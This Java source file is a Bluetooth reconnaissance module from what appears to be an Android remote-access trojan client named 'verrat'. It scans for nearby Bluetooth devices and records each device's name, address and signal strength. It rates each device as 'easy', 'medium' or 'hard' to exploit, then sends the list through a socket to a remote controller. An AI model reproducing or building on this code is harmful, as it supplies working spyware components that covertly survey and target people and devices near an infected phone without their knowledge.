package com.verrat.client.modules;

import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothDevice;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

import java.util.HashSet;
import java.util.Set;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

public class BluetoothScanner {
    private static final String TAG = "BluetoothScanner";
    private final Context ctx;

    public BluetoothScanner(Context ctx) { this.ctx = ctx; }

    public void scan(SocketClient socket) {
        BluetoothAdapter adapter = BluetoothAdapter.getDefaultAdapter();
        if (adapter == null || !adapter.isEnabled()) return;

        JSONArray result    = new JSONArray();
        CountDownLatch latch = new CountDownLatch(1);

        BroadcastReceiver receiver = new BroadcastReceiver() {
            @Override
            public void onReceive(Context context, Intent intent) {
                String action = intent.getAction();
                if (BluetoothDevice.ACTION_FOUND.equals(action)) {
                    BluetoothDevice device =
                        intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE);
                    short rssi =
                        intent.getShortExtra(BluetoothDevice.EXTRA_RSSI, Short.MIN_VALUE);
                    if (device != null) {
                        try {
                            JSONObject obj = new JSONObject();
                            obj.put("type",        "bluetooth");
                            obj.put("name",        device.getName() != null ? device.getName() : "");
                            obj.put("address",     device.getAddress());
                            obj.put("rssi",        rssi);
                            obj.put("is_rooted",   false);
                            obj.put("exploitable", assessBluetooth(rssi));
                            result.put(obj);
                        } catch (Exception e) { /* skip */ }
                    }
                } else if (BluetoothAdapter.ACTION_DISCOVERY_FINISHED.equals(action)) {
                    latch.countDown();
                }
            }
        };

        IntentFilter filter = new IntentFilter();
        filter.addAction(BluetoothDevice.ACTION_FOUND);
        filter.addAction(BluetoothAdapter.ACTION_DISCOVERY_FINISHED);
        ctx.registerReceiver(receiver, filter);
        adapter.startDiscovery();

        try { latch.await(30, TimeUnit.SECONDS); } catch (InterruptedException ignored) {}

        try { ctx.unregisterReceiver(receiver); } catch (Exception ignored) {}
        adapter.cancelDiscovery();

        if (result.length() > 0) {
            socket.emitData("nearby", result);
        }
    }

    /**
     * Rough exploitability estimate based on signal strength.
     * Strong signal (≥ -60 dBm) = easy range; medium = ≥ -80; weak = hard.
     */
    private String assessBluetooth(short rssi) {
        if (rssi >= -60) return "easy";
        if (rssi >= -80) return "medium";
        return "hard";
    }
}
